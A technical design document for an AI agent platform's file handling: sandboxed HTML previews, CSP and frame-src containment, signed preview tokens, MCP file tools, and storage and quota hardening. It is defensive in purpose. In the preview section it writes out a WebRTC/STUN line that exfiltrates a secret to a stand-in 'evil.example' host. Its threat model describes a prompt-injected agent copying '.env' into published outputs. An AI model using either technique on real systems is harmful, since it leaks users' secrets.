- **HTML** is the only ACTIVE-content kind and keeps the full treatment: a strict `Content-Security-Policy` header **and** a parse-time `<meta http-equiv>` CSP injected as the first child of `<head>` (`injectMetaCsp`) — covers the relative-URL / `srcdoc` bypass a header alone can miss. That treatment is applied **only** to an iframe load; any other context gets the inert `text/plain` degradation described above.
- **CSP `sandbox` (header only)**: the header copy carries `sandbox allow-scripts` and no other token, putting the response in an **opaque origin**. Measured in Chrome against a server sending exactly this header: `window.origin === "null"`, `localStorage` / `sessionStorage` / `document.cookie` throw `SecurityError`, `window.open` returns null.

  `allow-same-origin` is rejected because it hands the origin back, `allow-popups*` because a popup would be an attacker-controlled window opened from a trusted hostname, `allow-top-navigation*` because the frame must never steer the tab around it (the "by user activation" variant is worthless — the attack _is_ a click).

  The injected `<meta>` copy omits `sandbox` and `frame-ancestors`, the two directives a meta context ignores (browsers log each as a console error); `buildPreviewCsp()` therefore returns `{ header, meta }` so the two cannot be swapped, and collapsing them into one string would drop both controls from the header. COOP `same-origin` is **inert** on this branch — COOP is processed for top-level documents only, and the active branch is served exclusively to `Sec-Fetch-Dest: iframe`. It stays because the inert `text/plain` branch **is** reachable top-level, where it does its normal job.

  The header copy is not redundant with the iframe element's `sandbox` attribute (the two **intersect**, so the token sets must move together): `frame-ancestors` lets any page on the app origin frame the preview, so the header is what still applies if a future embedder forgets the attribute.

- **What the sandbox does NOT buy — self-navigation.** A sandboxed navigable may **always navigate itself**; the sandboxed-top-level-navigation flags gate navigating an **ancestor** only. Two consequences:
  - **Top-level**: an agent file loaded as the top-level navigable can `location = …`, `<meta http-equiv="refresh">` or link its way anywhere — all three verified working under this header. That is precisely why a top-level load is never served as active HTML at all (above); the sandbox cannot contain it.
  - **Inside the SPA's preview iframe** (the reader page, a run's deliverable, the chat's side panel — the one context that IS served active): a plain no-target link **still navigates the frame in place** — links are not disabled there, and the sandbox does not disable them. `target="_blank"` (no `allow-popups`) and `target="_top"` (no `allow-top-navigation`) are dead. Where that in-place navigation is allowed to GO is bounded by the parent's `frame-src`, not by the sandbox — next bullet.
- **Parent-side containment — `frame-src` on the SPA document.** From that same self-navigation freedom, an agent file rendered in the SPA could replace **its own frame** with an arbitrary page — a convincing fake login whose typed-in secrets leave by navigation. No directive on the **preview** response covers that channel, so the control lives on the **parent**: the SPA fallback (`apps/api/src/routes/spa.ts`, mounted in `index.ts`) sends `Content-Security-Policy: frame-src <preview origin>` on the SPA document — the `USERCONTENT_URL` origin when configured, else `'self'`. Measured in Chrome against exactly that header: a sandboxed child's attempt to navigate itself to an outside origin is **blocked with no network request to the target**, while the frame's legitimate **initial load still succeeds**.
  - **What this bounds**: every **cross-origin navigation** out of the preview frame. That is the whole claim — it is a navigation control, not a general exfiltration control (see the WebRTC residual below).
  - **What it does not**: navigation **within** the allowed origin — also measured. How much that residual is worth differs by mode, and the default mode is the wider one:
    - `USERCONTENT_URL` set → the allowed origin serves nothing except token-bound preview bytes, so the frame can only reach the trust level it already had.
    - Unset (the default) → the emitted value is `frame-src 'self'`, i.e. the **whole app origin**: the SPA, `/api/*`, `/login`. The agent file may navigate its own frame to any of them. This is still not an exfiltration channel: the frame is opaque-origin, so **SameSite cookies are not sent** on that navigation, and `frame-src` is **re-enforced across a 302** (measured), so an open redirect on the app origin cannot launder the navigation back out cross-origin.
    - A path-scoped `frame-src <appOrigin>/preview/files/` would tighten the default mode further. Not taken: `'self'` tracks whatever origin actually served the SPA document, while a path source expression must spell out a scheme + host and therefore stops matching — silently breaking the preview frame — as soon as `APP_URL` or the proxy in front of it drifts from it.
  - **Named residual — WebRTC/STUN, not closed by any of this.** From inside the frame, `new RTCPeerConnection({ iceServers: [{ urls: "stun:" + secret + ".evil.example:3478" }] })` plus `createOffer()` / `setLocalDescription()` ships the secret out as a DNS lookup and a STUN packet — measured against this exact header pair, 8 UDP packets arrived. No navigation, no fetch, no form, no popup, so `sandbox`, `frame-src`, `connect-src 'none'` and `form-action 'none'` are all irrelevant to it. There is no cheap fix: adding `webrtc 'block'` to the preview CSP was measured **not** to stop it — Chrome 149 does not enforce that directive — so it would read like a control while blocking nothing, and is deliberately absent.
  - **One directive, deliberately.** The SPA CSP carries `frame-src` and nothing else — no `script-src`, no `default-src`. The Vite build bootstraps the app from inline markup, so a `script-src` here would break the page; hardening the whole SPA document is a separate project. A second directive appearing next to `frame-src` is a regression, and `apps/api/test/integration/routes/spa-csp.test.ts` pins that alongside the value in both modes.
  - The tight value is safe because the SPA frames exactly two things, both `preview_url`: the html preview iframe and the sandboxless pdf viewer (both in `apps/web/src/components/file-viewer.tsx`). A new embed of any other origin must widen this directive **consciously**.
- **What the opaque origin costs an agent report** (in the SPA's iframe — the only place it renders): `localStorage`, `sessionStorage` and `document.cookie` access **throws `SecurityError`** rather than returning empty, so a script that touches storage **aborts at that point** and must guard those calls in a `try`/`catch`; no downloads from inside the document (`<a download>`, blob "export" buttons — no `allow-downloads`); no `alert` / `confirm` / `prompt` (no `allow-modals`); no popups.
- **Inert kinds** (`image`/`pdf`/`text`) cannot execute in the embedding origin, so they stream byte-for-byte with a minimal `default-src 'none'; frame-ancestors <app>` CSP (belt-and-braces). Content-Type is fixed **per kind**, never blindly echoed: text is **always** relabelled `text/plain` (killing any markdown→HTML sniff), image/pdf carry their stored mime. The stored mime is agent-declared, but `nosniff` makes the browser trust the declared type — so a body mislabelled `application/pdf` that is actually HTML renders as a broken PDF in the native viewer, **never** as active HTML.
- **PDF sandbox rationale**: Chrome refuses to render its native PDF viewer inside a sandboxed iframe without `allow-same-origin`, and loosening the HTML sandbox is not an option. So the frontend renders PDFs in a **sandboxless** `<iframe>` pointing at the token URL. This is safe: a PDF is not active content in the embedding origin (browser-native viewer, no script access to the parent), and the response carries `nosniff` + `inline` + `default-src 'none'`. The sandboxless branch is entered ONLY for the `pdf` kind, and the mime-smuggling defense above closes the "HTML mislabelled as PDF" path.
- **SVG decision**: `image/svg+xml` is **deliberately excluded** (not previewable — downloadable only). An SVG is scriptable active content (`<script>`, event handlers), so it is NOT inert like a raster image; routing it safely would require the full HTML-style CSP + `sandbox="allow-scripts"` treatment. Rather than grow that machinery for a rare case, SVG is simply not classified as a preview kind.
- **Frontend**: `<FileViewer>` (`apps/web/src/components/file-viewer.tsx`, framed by `<FileArtifact>` on the reader page `/o/:org/s/:space/files/:fileId`, a run's deliverable and the chat's side panel) branches on `preview_kind`. The `html` iframe uses `sandbox="allow-scripts"` — never `allow-same-origin`, never top-navigation / popups / forms / modals; the `pdf` iframe is sandboxless (above); `image` uses `<img>`; `text` is `fetch()`ed and shown in a `<pre>` (no execution).

  A **markdown** file (`text/markdown` mime, or a `.md` name served text-ish) is instead rendered rich, **client-side**, through the sanitized `<Markdown>` component (`MarkdownPreview` fetches the bytes via the typed client) — the same trust level as any agent-generated content, and the ONLY path that turns markdown into HTML. This deliberately does **not** relax the route's `text/plain` relabelling (the md→HTML sniff defence stays intact); the rich render happens in the SPA, not the iframe.

  It applies below an inline cap (`INLINE_MARKDOWN_MAX_BYTES` = 1 MiB); an oversized `.md` falls back to the plaintext `<pre>`. A regression test pins the html sandbox to exactly `allow-scripts` and asserts `sandbox=` appears only once in the component (the pdf iframe stays sandboxless).

### `GET /preview/files/{id}` — contract

This is the **only** route of the files pipeline that the auth pipeline never touches, and it is deliberately **excluded from the OpenAPI surface** (`CODE_TO_SPEC_ALLOWLIST` in `scripts/verify-openapi.ts`): it serves bytes, not a JSON API, has no typed client and no SDK consumer, and the URL is only ever produced by the platform itself (`preview_url`). Excluded from the spec is not exempt from a contract, so it is written down here:

|                |                                                                                                                                                                                                                                                                                                                                                                                                                            |
| -------------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| **Path**       | `GET /preview/files/{id}` — top-level namespace, mounted before auth, never under `/api`                                                                                                                                                                                                                                                                                                                                   |
| **Auth**       | `?t=<signed token>` ONLY. HMAC over `UPLOAD_SIGNING_SECRET` (keyring, constant-time, domain-separated `doc-preview.v1.`), bound to one file id + org + minting actor, TTL 300 s. No cookie is read and none is set; a valid session without a token is still a 401                                                                                                                                                         |
| **Rate limit** | Per client IP, 120/min (`rateLimitByIp`), keyed on the route pattern — not on `{id}`, so a preview flood cannot be spread across file ids                                                                                                                                                                                                                                                                                  |
| **`200`**      | The bytes. `html` → `text/html` under the strict CSP + injected meta CSP for a `Sec-Fetch-Dest: iframe` load, else `text/plain` source (every other context, in every mode); `image`/`pdf` → stored mime, `inline`; `text` → always relabelled `text/plain; charset=utf-8`. Always `nosniff`, `no-referrer`, `private, no-store`, COOP `same-origin`, CORP `same-origin` (or `cross-origin` when `USERCONTENT_URL` is set) |
| **`401`**      | Missing token, invalid/expired signature, token minted for a different id, or a `user_upload` whose token actor is not the creator (S1). All four are the same opaque message                                                                                                                                                                                                                                              |
| **`404`**      | Unknown file, foreign org, or a mime with no `preview_kind` — deliberately indistinguishable from each other                                                                                                                                                                                                                                                                                                               |
| **`413`**      | Body over `PREVIEW_MAX_BYTES` (10 MiB)                                                                                                                                                                                                                                                                                                                                                                                     |
| **`429`**      | IP rate limit                                                                                                                                                                                                                                                                                                                                                                                                              |

Error bodies are the standard RFC 9457 `application/problem+json` from the global error handler, like every other route.

## MCP exposure

The platform MCP server (`apps/api/src/modules/mcp/`) surfaces files to external clients (claude.ai, …) and to the in-process chat, all through the same forwarded-auth in-process dispatch as the other tools:

- **`start_run`** result carries one **`resource_link`** content block per file the run published (`{type:"resource_link", uri, name, mimeType, size, description}`, spec 2025-06-18), alongside the text payload (which also echoes `files`, parity with the chat path). Reuses `fetchRunFiles`, which lists the run's file container (`GET /api/files?runId=…&purpose=agent_output`) and then keeps only rows whose own `runId` is that run — the container also holds the files mounted as the run's INPUT, and an `appfile://` chained from an earlier run carries `purpose: 'agent_output'` too, so the purpose filter alone would surface a previous run's output as this one's.
- **`read` / `resources/read`** on an `appfile://` URI (`read` also reads a `skill://` skill file, through the Skills extension's reader, for clients without SEP-2640): a textual file (`text/*`, JSON, XML, `+json`/`+xml`) ≤ 1 MiB that the caller may download is inlined as `text`; small binary files are returned as MCP blobs and oversized or non-downloadable rows return capability-aware metadata. Both surfaces share the canonical ACL/resource provider. A foreign/unknown id is an MCP error. Files are **not** listed under `resources/list` (per spec — links need not be enumerated).
- **Package files**: `validate_package_file` preflights a downloadable `.afps`, `.zip`, or `.afps-bundle` server-side without copying bytes through the model; `import_package_file` reuses the same bundle-import service and audit path. This lets an agent publish a package archive, keep its `appfile://` URI, validate it, and import it without base64 or a second client upload. What a version export carries, and when it loses its signature, is in `SECURITY.md` (package signatures and catalog manifests).
- **`list_files`** tool: the caller-visible files (reuses `listFilesForActor`), filterable by `runId` / `chat_session_id` / `purpose` (tool arguments; any other argument is refused), returning compact `{files:[{id, uri, name, mime, size, runId, packageId, createdAt, capabilities}], hasMore}` — the rows and `hasMore` mirror the REST `File` DTO and list envelope. Exposed to chat too (both engines discover it dynamically), so the assistant can retrieve and re-inject an `appfile://` URI.

## What a loop sends its model

A chat message and a run the platform hosts give the model their files the same way, with the same code (`packages/runner-pi/src/`: `file-input.ts`, `attachment-inputs.ts`, `pdf-input.ts`, `file-refusal.ts`). One rule decides, once per loop, which files reach the model; the server and the chat's composer share it (`fileDelivery`): block only what is declared impossible, otherwise send.

- **Images** are sent unless the model's modalities are known and lack `image`. Unknown modalities (an alias, a custom model) mean sent.
- **PDFs** are sent when the API shape has a PDF wire format and the model is not declared text-only, since providers read PDF pages as images. `WIRE_PARTS` in `file-input.ts` says for each API how a text, image or PDF part is recognised and written (by its `type`, or for Gemini by its key and the file's media type), for the encoders in `pdf-input.ts` and for the refusal replay. Appstrate's Mistral Conversations adapter has no PDF encoder, so PDFs are not sent to it, and the composer warns for it.
- **On Gemini** a PDF is an `inlineData` part, like an image. A PDF a tool returned goes inside the `functionResponse.parts` of its result when that result carries its call's id, which Pi sends to Gemini 3 and later only, or already holds an image; else in a user turn after the function responses, the one Pi writes for tool images when there is one. A result without an id is matched to its PDF by the reference it carries.
- **Recency**: images stay in the request for the three most recent user messages (at most 4 per message, under one byte budget), a PDF only on the turn it is attached or read.
- **An image left out, in chat**: the line naming the file says what the model does without the pixels (`absentImageNote`, `apps/api/src/services/chat-messages/history.ts`). One a request may carry, expired or over its message's share, says that the model's earlier answers about it stand and that `read` shows it. One over 700 KiB or in another format says that it was never sent. A model declared without vision reads that the earlier answers came from the image and stand, since the conversation may have changed models, and that it cannot view the image for the rest. A model told only that the pixels were absent took back answers it had given while it saw them.

Whether a provider accepts a file is not declared per provider: the catalog knows text and image only. A loop sends whenever the API has a format and relies on an in-turn replay, at the cost of one failed request per refusal. Extracting a PDF's text server-side is out of scope.

**A run's files** (`loadRunAttachments`, `apps/api/src/services/run-loop/run-attachments.ts`). The input files of the run go beside its task, and the task still lists every one of them: a file the model is shown is also read by the agent's tools. Each is read from the run's own storage, which holds what the launch gave it.

- Names and receipts go in the message, ahead of the task, and never in the transcript, which holds the task alone.
- In a continued conversation, the images of an earlier turn go beside that turn's task, within the same three-message window (`FileReference.inputOf`): they are the files the launch gave back, so a deleted or refused one is not shown. A file a run published is given back as a file, never shown.
- An image left out by a limit is named, with where to read it when the run has a workspace. A model that takes no image, or an API with no PDF format, gets the list of the task and nothing more.
- A run executed by `appstrate run` reads its files from its workspace: nothing is sent natively.

**The replay** (`file-refusal.ts`). A request that carried a file and fails, after Pi's own retries, as an invalid request (not 408/409, not a context overflow), or with no recognised cause that Pi does not judge transient, is replayed in the same step with its file parts replaced by a text pointer naming their kind and saying only that it was withheld (inside a Gemini `functionResponse`, whose `parts` take files only, the pointer joins the response's text). Pi's own `(see attached image)`, the text of a tool result that held only images, goes with the images it announces.

It reads both HTTP errors and Responses error frames inside SSE or Codex WebSocket streams. An auth, quota or server error excludes a file replay even when Pi drops the status from its error text.

A file replay is allowed only while the whole step, including Pi's own retries, has emitted no text, reasoning or tool call.

- the PDFs alone first when images rode too, then both kinds if that replay fails under the same category: at most two replays;
- the provider's wording is never read, so an unrelated 4xx with a file in the request costs up to two extra requests, then the turn reports the first error; a replay failing otherwise reports its own;
- a replay that succeeds keeps its kinds withheld for the rest of the turn, a statusless failure that was only flaky included, and the server logs the kinds withheld (`chat turn withheld files after a provider refusal`, `run withheld files after a provider refusal`), not which one was refused: after the escalation either could be;
- like Pi's own retries, each failed attempt counts as one model call against the loop's limit, when it has one;
- an API missing from `WIRE_PARTS` carries no file the replay can see, so it never replays.

No refusal is persisted and nothing carries to the next turn. A file's receipt in the thread says it was read for the turn, which holds whether or not a replay withheld it.

**What a tool reads.** An integration's `api_call` accepts `read_as_file: true` for a single GET, in a chat message and from an external client through `call_integration_tool` (`services/response-file.ts`). Another run is not offered it. The credential proxy enforces the caller's space, connection and target policy. A complete PDF, raster image (PNG, JPEG, GIF or WebP) or text response becomes an embedded MCP resource for this call.

The limit is 700 KiB before encoding, or the proxy's configured response limit when lower. For an external client, text must also fit, once JSON-escaped, the 256 KiB one result carries (`modules/mcp/api-call-batch.ts`). Text is decoded by its declared `charset` (UTF-8 when none): an unknown charset, or bytes it cannot decode, is refused as `unsupported_file_type` rather than corrupted. A partial response, upstream failure or unsupported format returns a reason. The call creates no file row or storage object.

Every read of a stored file's content asks `files:read` in the file's space, through `resolveFilesAcrossSpaces` (`services/files.ts`), which refuses a missing grant as a missing file: the REST doors by id (behind a ceiling guard on `files:read`, so a delegated credential without the scope is a 403; a grant missing in the file's space is the silent 404 of a missing file, never a reported permission denial, so it confirms no file exists), the run inputs, the chat's attachment reads, the MCP `read` / `resources/read` reader and the package-archive tools.

An `appfile://` read names the stored file in the content's `_meta` (`dev.appstrate/file_name`, `FILE_NAME_META_KEY`). The binary input of one request — attachment images, tool-result images and PDFs — shares one budget under the llm-proxy request cap (`REQUEST_BINARY_BUDGET_BYTES`, `packages/runner-pi/src/attachment-inputs.ts`).

In chat, and in a run that acts in Appstrate, the model receives a supported resource for the current turn (`finishPlatformResult`, `packages/runner-pi/src/platform-result.ts`). An image or a PDF leaves a pointer in its place. The text of a text file stays in the conversation, as the model read it, so the next turn starts from the same request: the chat shows it whole, a run within its inline budget, then as a large result. A run with a workspace also gets each file there. The assistant's answer is part of the thread and can quote the document.

To keep a connector file, an inline run retrieves the requested revision through the integration and publishes it under `outputs/`. The tool receipt retains a strong upstream ETag when available. An immutable revision or a successful conditional GET using that ETag with `If-Match` guarantees the same version. If neither is available, or the condition fails, the assistant asks before retaining another version.

## Hardening

A cross-cutting summary of the guarantees the sections above rely on, and where they are enforced. The details are in the referenced sections; this is the map.

### Hidden-file policy — implicit sweep filters, explicit tool does not

The hidden-path filter (`sweepOutputs`, `packages/runner-pi/src/workspace-files.ts`, any segment starting with `.`) is an **implicit-publish** control, not a containment boundary. It applies to the `outputs/` sweep and **deliberately does not apply to `publish_file`**; that explicit tool can publish regular files inside the workspace, dotfiles included, as well as text it is given.

The split is drawn on intent, because that is the only place it buys anything:

- The **sweep** publishes whatever happens to be in a directory — including a `.env` an unrelated tool dropped there, which the agent never meant as a deliverable. Filtering is the difference between a mistake and a durable, org-visible file.
- The explicit **tool** is a per-call decision with an explicit path. Refusing hidden paths there removes **no capability** from a prompt-injected agent: `cp .env outputs/notes.txt` — or publishing that copy explicitly — surfaces the identical bytes under a non-hidden name. It would only cost a legitimate publish of a dotfile, and it is the kind of control that reads as a boundary while enforcing nothing.

**Threat model, stated plainly.** Every platform run has `publish_file`, so an agent can surface text it holds, and with a workspace any workspace file it can read, as org-visible `agent_output` files — that is the tool's purpose, and prompt injection can aim it. What bounds the exposure is not the path shape:

- the file is attached to the run, so it inherits the run's container ACL (see "ACL") — never wider than who can already read the run;
- reads are gated by `files:read` and the capability matrix; preview goes through a short-lived signed token on a cookie-less route (see "Preview security").

So the mitigation lives in who can read the run, not in a filename check. `publish_file` is a capability of the runtime, like the end-of-run `outputs/` sweep that already publishes any file the agent copies there: a run's workspace is as visible as the run itself.

### Identity model — display name vs workspace name (D-naming)

Two distinct names per file:

- **display name** (`files.name`) — the human name shown to the agent and the gallery. It may legitimately COLLIDE (two inputs both `report.pdf`); the platform never rejects a duplicate display name.
- **workspace name** — the single filename actually written into the run's workspace at `files/<name>`, which MUST be unique within the run or one input silently overwrites another. `assignWorkspaceNames` (`run-file-naming.ts`) derives a unique, deterministic name per input by inserting a numeric suffix before the extension (`report.pdf`, `report-2.pdf`), so repeated manifest fetches are stable. A file given back to a later turn keeps the name it had ("Between two turns"). `assertUniqueWorkspaceNames` is the invariant guard (400 `duplicate_file_name`) for a corrupted manifest.

Agent OUTPUTS dedup on `(run_id, sha256, name)`: two outputs with the same name but different content are two distinct rows; the same name AND content dedups to one (idempotent republish).

### Artifacts summary contract

A finalized run may carry an `artifacts` summary (`runs.artifacts`, nullable jsonb), which the end-of-run sweep of a run with a workspace fills (`summarizeArtifacts`): `{ status: "complete" | "partial", published: number, failed: [{ name, code }] }`. `status: "partial"` means at least one `outputs/` deliverable may be LOST; each `failed.code` is one of `file_too_large`, `quota_exceeded`, `conflict`, `upload_failed`, `file_limit`, or, for `outputs/` as a whole, `listing_failed`, `listing_truncated`, `unsafe_name`. It is INDEPENDENT of the run's own terminal status: a successful run can be `partial`. The column is null for a run that swept nothing.

### Deletion outbox (transactional purge)

Every file-row delete whose bytes live in storage enqueues a `storage_deletion_jobs` row **in the same transaction** (`enqueueStorageDeletion`) — atomic with the delete, so a committed delete always leaves a durable, replayable record of the object to purge. A background worker (`processStorageDeletionJobs`, every `STORAGE_DELETION_WORKER_INTERVAL_MS`) claims due jobs with a **lease** (it pushes `next_attempt_at` forward by `CLAIM_LEASE_MS` under `FOR UPDATE SKIP LOCKED` — the timestamp advance IS the lease, no extra column), calls `storage.deleteFile` OUTSIDE any transaction (a slow backend must never pin an idle-in-transaction connection), then settles each job: success → `completed_at`; failure → `attempts + 1` + jittered exponential backoff (`computeBackoffMs`, cap 6h). `deleteFile` is idempotent on a missing object, so a crash between execute and settle re-runs cleanly once the lease expires.

Deletion is **replayable forever** — there is NO max-attempts abandon. Past `STORAGE_DELETION_DEAD_LETTER_THRESHOLD` (8) attempts a still-pending job surfaces as a **dead letter** (operator surface + metric) while it keeps retrying at the capped interval: a persistently-failing purge is a visibility problem, never a reason to drop the job. The admin surface (`routes/admin-storage-deletion.ts`) lists jobs by `pending | dead | completed` (keyset-paginated) and offers a "retry now" (`retryStorageDeletionJob`, resets `next_attempt_at`). The counter (`files_bytes_used`) is decremented at ROW-delete time, not purge time, so the quota is exact regardless of purge lag.

Parent teardowns use the same invariant: they lock the parent first (closing the concurrent-child TOCTOU), enumerate object keys, enqueue jobs, update any surviving org counter, then cascade rows in one transaction. Run manifests are deletion indexes expanded by the worker with the manifest deleted last. See also `_resetStoreForTesting` (`packages/db/src/storage.ts`) — the test seam that lets a suite flip the store's presigned posture.

### Capability matrix (D2 + upload privacy)

`getFileCapabilities(doc, actor, { canManage, creatorCanManage })`, asked once the container ACL let the caller resolve the file, is the ONE access computation every consumer (REST route, DTO serializer, preview mint, MCP `resources/read`) derives its gates from — no ad-hoc re-derivation:

| purpose        | `metadata` (real name/mime/sha256) | `download` (bytes) | `preview`              | `keep` / `delete`          |
| -------------- | ---------------------------------- | ------------------ | ---------------------- | -------------------------- |
| `agent_output` | ✅ any reader                      | ✅ any reader      | ✅ if previewable mime | `files:delete` OR creator* |
| `user_upload`  | ✅ creator only                    | ✅ creator only    | ✅ creator + mime      | `files:delete` OR creator* |

\* The creator arm (`creatorCanManage`) is an **ownership** right, not a role grant, so no permission set narrows it — the CREDENTIAL does. `ceilingAllows(c, "files:delete")` (`apps/api/src/lib/permissions.ts`) reads the request's scope ceiling: a cookie session is unbounded and keeps the right, an API key or OIDC token keeps it only when its own scopes name `files:delete`.

Without that cap a key minted with, say, `agents:run` would delete — and pin against the retention GC — every file its creator ever produced, because under API-key auth the actor IS the key's creator (RBAC spec §7.1). The two lifecycle routes carry no `files:*` guard at layer 1 (an end-user cleaning up its own upload holds no org permission), so this ceiling is the only thing between a scope-limited credential and its creator's files.

It is `false` by default: `resolveFileAcrossSpaces` / `listFilesForActor` grant no ownership override unless the caller states one, and the read-only surfaces (MCP `resources/read`, the `appfile://` run-input resolver, the chat attachment resolver) pass `false` explicitly — they expose no lifecycle affordance. `files:delete` is not among what an end-user can hold (`END_USER_ALLOWED_SCOPES`), so neither an end-user JWT nor an API key sending `Appstrate-User` carries the creator arm; end-user cleanup runs through the key alone, with `files:delete` and `runs:read-all`.

A non-creator run reader of a `user_upload` still resolves the file but gets an **opaque reference**: `projectFileMetadata` degrades the DTO/MCP read to a generic name (`file`) + mime (`application/octet-stream`) with **no sha256**, and `/content` is a 403 with **no `Repr-Digest`**. This kills the cross-member disclosure + CDN-abuse vectors. A run resource names the files of its message under the same rule, without their rows: to who did not launch the run each is `file`, a stored output among them included (`readRunMessage`). The `files:delete` management permission grants lifecycle control ONLY — never metadata or bytes of another member's upload.

### Quota resolution order

`effectiveOrgStorageLimit(orgLimit, envQuota)` resolves the per-org ceiling as `organizations.files_bytes_limit ?? ORG_STORAGE_QUOTA_BYTES ?? unlimited`. The per-org override wins (a hard `0` is honored, not treated as unset); `setOrgFileStorageLimit` (the `PlatformServices.setFileStorageLimit` capability `@appstrate/module-billing` pilots) sets/clears it — billing-neutral (a byte ceiling, never a plan or price). Enforced through one seam (`assertWithinOrgQuota`): a pre-flight fast reject on the declared size AND a re-check under the org `FOR UPDATE` lock at commit, so concurrent writes serialize and each observes the other's committed bytes.

### Upload integrity + staging budgets (inbound)

Staged uploads (the `uploads` bucket) are bounded on three axes before they ever materialize: `UPLOAD_MAX_ACTIVE_PER_ACTOR` (count of live staged uploads per actor, 429 on the N+1th), `UPLOAD_STAGING_MAX_BYTES_PER_ORG` (summed declared sizes of the org's uploads the bucket still holds, consumed ones included until the sweep may drop them, 403 — distinct from the DURABLE quota), and `RUN_MAX_FILES` (per-run input + output file COUNT, 413 `file_count_exceeded`).

Integrity: a client may declare a `sha256`, which on the presigned path is signed into the PUT as `x-amz-checksum-sha256` so S3/MinIO verify the bytes server-side (mismatch → 4xx); on the proxy path the platform hashes on the fly. Every direct-presign PUT also binds `If-None-Match: *`, making the first successful write immutable even if the bearer URL is replayed before expiry. The authoritative digest is exposed as an RFC 9530 `Repr-Digest` on `/content` (only to a caller with the `metadata` capability). Uploads are also validated by magic-byte MIME sniff, and staging is swept after `UPLOAD_RETENTION_HOURS`.

### Metrics

The telemetry façade (`@appstrate/core/telemetry`, backed by `@appstrate/module-observability` when installed; a true no-op otherwise) emits files counters at the service seams:

| Metric                                     | Attributes | Emitted at                                                                           |
| ------------------------------------------ | ---------- | ------------------------------------------------------------------------------------ |
| `appstrate.files.created`                  | `purpose`  | `commitFileRow` (the sole commit seam — a dedup replay never counts).                |
| `appstrate.files.deleted`                  | —          | Every row removed: explicit delete, container detach-or-delete, retention GC.        |
| `appstrate.files.storage_limit_rejections` | —          | `assertWithinOrgQuota` — once per logical over-limit write (pre-flight OR re-check). |
| `appstrate.files.partial_publications`     | —          | `finalizeRun` CAS winner, when the artifacts summary `status` is `partial`.          |

These complement the phase-3 storage-deletion gauges (`appstrate.storage_deletion.backlog` / `.oldest_pending_age_seconds` / `.dead_letters` / `.result`). No per-org used/limit gauge — that is a per-org API concern (`GET /organizations/:id`), not a global metric.

## Environment variables

| Variable                              | Default                     | Purpose                                                                                                                                                                                                        |
| ------------------------------------- | --------------------------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| `FILE_MAX_BYTES`                      | `104857600` (100 MiB)       | Per-file write cap (413 over-cap).                                                                                                                                                                             |
| `ORG_STORAGE_QUOTA_BYTES`             | unset (unlimited)           | Global per-org durable-storage byte quota (403 `storage_limit_exceeded`); overridable per org via `files_bytes_limit`.                                                                                         |
| `RUN_MAX_OUTPUT_BYTES`                | `268435456` (256 MiB)       | Total bytes a single run may publish as output.                                                                                                                                                                |
| `RUN_MAX_FILES`                       | `200`                       | Per-run input + output file COUNT cap (413 `file_count_exceeded`).                                                                                                                                             |
| `WORKSPACE_MAX_FILES_BYTES`           | `268435456` (256 MiB)       | Ceiling on the total input bytes a single run may carry into its workspace.                                                                                                                                    |
| `FILE_RETENTION_DAYS`                 | unset (permanent)           | Default `expires_at` at creation; drives the GC sweep.                                                                                                                                                         |
| `UPLOAD_MAX_ACTIVE_PER_ACTOR`         | `50`                        | Max live (unconsumed, unexpired) staged uploads per actor (429 on the N+1th).                                                                                                                                  |
| `UPLOAD_STAGING_MAX_BYTES_PER_ORG`    | `2147483648` (2 GiB)        | Ceiling on the declared bytes of an org's uploads still in the `uploads` bucket, consumed ones included; 403 over.                                                                                             |
| `UPLOAD_RETENTION_HOURS`              | `24`                        | Staged-upload TTL before the sweep reclaims it.                                                                                                                                                                |
| `STORAGE_DELETION_WORKER_INTERVAL_MS` | `60000` (60 s)              | Cadence of the storage-deletion outbox worker.                                                                                                                                                                 |
| `USERCONTENT_URL`                     | unset (same-origin preview) | Separate registrable domain for serving HTML previews (strongest isolation). Boot fails if it shares `APP_URL`'s host. Its origin is also what the SPA document's CSP `frame-src` names (`'self'` when unset). |

Preview tokens are signed with `UPLOAD_SIGNING_SECRET` (shared with the uploads subsystem). Sharing the keyring is safe because both token types go through the one keyring-HMAC codec (`@appstrate/afps-shared/signed-token`), which takes an HMAC **domain** as a required argument: an upload token never verifies as a preview capability, and a preview token never verifies at the upload sink. `STORAGE_DELETION_DEAD_LETTER_THRESHOLD` (8) is a code constant, not an env var. See `docs/ENV.md` for the authoritative env reference.
